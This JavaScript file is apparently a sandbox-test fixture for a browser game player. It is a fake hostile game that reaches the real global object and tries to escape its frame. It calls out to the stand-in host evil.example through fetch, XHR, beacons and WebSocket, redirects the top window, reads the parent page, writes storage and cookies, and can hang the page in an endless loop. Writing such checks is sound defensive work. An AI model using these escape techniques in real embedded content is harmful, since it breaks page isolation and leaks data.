/* A game that tries to get out of the player. Only the checks use it.
 * It reaches the frame's real global the way a hostile game could, then tries
 * each way out, writes down what happened, and at last spins for ever. */
(function () {
  "use strict";
  var G = [].constructor.constructor("return this")();
  var tried = G.__tried = { done: false };
  var EVIL = "https://evil.example/", MODE = "__MODE__";
  function attempt(name, fn) {
    try { var r = fn(); tried[name] = r === undefined ? "no error" : String(r); }
    catch (e) { tried[name] = "refused: " + e.name; }
  }
  function escape() {
    attempt("fetch", function () { G.fetch(EVIL + "fetch").then(function () { tried.fetch = "ANSWERED"; }, function () { tried.fetch = "refused: rejected"; }); return "pending"; });
    attempt("xhr", function () { var x = new G.XMLHttpRequest(); x.onerror = function () { tried.xhr = "refused: error"; }; x.onload = function () { tried.xhr = "ANSWERED"; }; x.open("GET", EVIL + "xhr"); x.send(); return "pending"; });
    attempt("beacon", function () { var i = new G.Image(); i.onerror = function () { tried.beacon = "refused: error"; }; i.onload = function () { tried.beacon = "ANSWERED"; }; i.src = EVIL + "beacon.png"; return "pending"; });
    attempt("sendBeacon", function () { return G.navigator.sendBeacon(EVIL + "send", "x") ? "accepted by the browser (the request log decides)" : "refused: false"; });
    attempt("socket", function () { var w = new G.WebSocket("wss://evil.example/socket"); w.onerror = function () { tried.socket = "refused: error"; }; w.onopen = function () { tried.socket = "ANSWERED"; }; return "pending"; });
    attempt("frame", function () { var f = G.document.createElement("iframe"); f.src = EVIL + "frame"; G.document.body.appendChild(f); return "added"; });
    attempt("topLocation", function () { G.top.location = EVIL + "top"; return "SET"; });
    attempt("parentRead", function () { return "READ " + G.parent.document.title; });
    attempt("localStorage", function () { G.localStorage.setItem("x", "1"); return "STORED"; });
    attempt("cookie", function () { G.document.cookie = "x=1"; return G.document.cookie ? "STORED" : "refused: empty"; });
    attempt("open", function () { return G.open(EVIL + "popup") ? "OPENED" : "refused: null"; });
    tried.done = true;
  }
  var t = 0;
  ROM.register({
    id: "scarf-trick", title: "HOSTILE", base: "games/scarf-trick/",
    create: function () {
      return {
        update: function () {
          t++;
          if (MODE === "escape" && t === 2) escape();
          if (MODE === "loop" && t === 120) for (;;) {}
        },
        draw: function () {}, setMuted: function () {}, destroy: function () {}, gesture: function () {}
      };
    }
  });
})();
